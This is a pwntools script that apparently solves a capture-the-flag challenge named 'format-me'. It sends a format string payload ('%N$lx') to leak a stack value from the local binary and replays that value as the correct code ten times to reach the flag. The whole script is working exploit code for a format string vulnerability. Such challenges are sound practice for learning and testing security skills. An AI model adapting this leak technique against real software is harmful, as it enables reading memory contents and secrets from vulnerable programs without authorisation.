#!/usr/bin/env python3
from pwn import *
import os, re

context.terminal = ['tmux', 'splitw', '-h']
exe = ELF("./format-me")

OFFSET = int(os.getenv("OFFSET", "9"))

r = process([exe.path])

r.recvuntil(b"Welcome to the package sending service!\n")

HEX = re.compile(br'^[0-9a-fA-F]+$')

for _ in range(10):
    r.recvuntil(b"Recipient? ")

    r.sendline(f"%{OFFSET}$lx".encode())

    r.recvuntil(b"Sending to ")
    leak = r.recvuntil(b"...\n", drop=True).strip()

    tok = leak.split()[-1]
    if not HEX.match(tok):
        log.error(f"Unexpected leak: {leak!r}; try a different OFFSET")
        r.close()
        raise SystemExit(1)
    val = str(int(tok, 16)).encode()

    r.recvuntil(b"Guess? ")
    r.sendline(val)

    r.recvuntil(b"Correct code! Package sent.\n")

r.recvuntil(b"Here's your flag: ")
r.interactive()
